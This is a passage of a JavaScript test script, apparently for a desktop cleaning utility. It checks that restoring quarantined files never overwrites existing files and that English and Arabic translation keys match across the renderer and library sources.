    fs.writeFileSync(path.join(dd, 'quarantine', 'x_0.bin'), 'A'); fs.writeFileSync(path.join(dd, 'quarantine', 'x_1.bin'), 'B'); const orig2 = path.join(root, 'q1-orig', 'b.txt');
    fs.writeFileSync(path.join(dd, 'quarantine', 'manifest.json'), JSON.stringify([{ id: 'x', label: 'x', cat: 'c', at: 1, acts: [{ t: 'file', orig, q: 'x_0.bin' }, { t: 'file', orig: orig2, q: 'x_1.bin' }] }]));
    fs.writeFileSync(orig2, 'someone else'); const r1 = await gd.restore(dd, 'x'); assert.ok(!r1.ok && fs.existsSync(orig) && fs.readFileSync(orig2, 'utf8') === 'someone else', 'never overwrite'); assert.strictEqual(JSON.parse(fs.readFileSync(path.join(dd, 'quarantine', 'manifest.json'), 'utf8'))[0].acts.length, 1, 'only the step left stays');
    fs.unlinkSync(orig2); const r2 = await gd.restore(dd, 'x'); assert.ok(r2.ok && fs.readFileSync(orig2, 'utf8') === 'B'); assert.strictEqual(JSON.parse(fs.readFileSync(path.join(dd, 'quarantine', 'manifest.json'), 'utf8')).length, 0); ok('quarantine restore: a retry finishes what is left and never overwrites'); }
  // ---- i18n coverage ----
  global.window = {}; require('../renderer/i18n.js'); require('../renderer/roadmap-i18n.js'); require('../renderer/cleaner-review-ui.js'); require('../renderer/verified-ui.js'); const I = window.I18N; assert.strictEqual(Object.keys(I.en).length, Object.keys(I.ar).length);
  for (const k of Object.keys(I.en)) assert.ok(k in I.ar, 'ar missing ' + k); for (const k of Object.keys(I.ar)) assert.ok(k in I.en, 'en missing ' + k);
  const miss = []; for (const fn of fs.readdirSync(path.join(__dirname, '..', 'renderer')).filter((x) => x.endsWith('.js') && x !== 'i18n.js')) { const s = fs.readFileSync(path.join(__dirname, '..', 'renderer', fn), 'utf8'); for (const m of s.matchAll(/\bT\('(\w+)'\)/g)) if (!(m[1] in I.en && m[1] in I.ar)) miss.push(fn + ':' + m[1]); }
  assert.deepStrictEqual(miss, []);
  const dyn = []; for (const p of fixes.list()) for (const pre of ['pb_t_', 'pb_d_', 'pb_c_']) if (!(pre + p.id in I.ar)) dyn.push(pre + p.id);
  const src = fs.readFileSync(path.join(__dirname, '..', 'lib', 'fixes.js'), 'utf8') + fs.readFileSync(path.join(__dirname, '..', 'lib', 'svc.js'), 'utf8'); for (const m of src.matchAll(/k: '(\w+)'/g)) if (!('pb_f_' + m[1] in I.ar) && !('pb_s_' + m[1] in I.ar)) dyn.push('pb_?_' + m[1]);
  const vs = fs.readFileSync(path.join(__dirname, '..', 'lib', 'vscan.js'), 'utf8'); for (const m of vs.matchAll(/id: '(\w+)'(?:, p: \{ k: '(\w+)')?/g)) { const key = 'vs_r_' + m[1] + (m[2] ? '_' + m[2] : ''); if (!(key in I.ar) && !['strong', 'medium', 'light'].includes(m[1])) dyn.push(key); }
  assert.deepStrictEqual(dyn, []); ok('i18n: ar/en match, all static and dynamic keys exist');
  console.log('RUN2 PASSED');
})().catch((e) => { console.error('FAIL', e); process.exit(1); });
